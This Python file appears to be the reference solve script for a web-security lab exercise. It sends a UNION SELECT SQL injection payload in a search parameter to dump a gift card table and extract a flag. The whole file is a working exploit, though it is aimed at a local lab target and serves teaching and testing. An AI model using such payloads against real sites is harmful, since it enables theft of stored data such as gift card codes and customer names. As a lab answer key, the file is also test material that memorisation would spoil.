#!/usr/bin/env python3
"""Reference exploit for lab 6 (Search).

Usage: python solve.py http://127.0.0.1:<port>

The search view pastes `q` into the SQL with an f-string. The query selects 4 columns, so a
UNION SELECT of 4 columns from the gift card table shows its rows in the results table.
Prints {"main": "FLAG{...}"} and exits 0 on success.
"""
import json
import re
import sys
import urllib.parse
import urllib.request

PAYLOAD = "zz' UNION SELECT id, code, issued_to, balance FROM catalog_giftcard --"


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")

    url = f"{base}/?" + urllib.parse.urlencode({"q": PAYLOAD})
    page = urllib.request.urlopen(url, timeout=10).read().decode()

    match = re.search(r"FLAG\{[0-9a-f]+\}", page)
    if not match:
        sys.exit("no flag in the search results")
    print(json.dumps({"main": match.group(0)}))


if __name__ == "__main__":
    main()
